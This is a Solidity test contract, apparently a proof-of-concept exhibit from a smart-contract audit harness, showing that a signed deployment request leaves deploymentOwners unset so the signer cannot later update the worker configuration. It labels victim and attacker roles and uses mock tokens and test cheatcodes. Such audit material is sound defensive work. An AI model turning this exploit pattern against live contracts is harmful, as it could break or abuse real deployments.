// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 signerPk = 0xA11CE;
        address signer = vm.addr(signerPk);
        address relayer = address(0xBEEF);
        address worker = address(0xCAFE);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(signer);

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 1000e18);

        vm.prank(signer);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken),
                pid,
                requestID,
                "updatedConfig"
            )
        );

        assertFalse(ok, "signer should be unable to update due to unset deploymentOwners");
    }
}
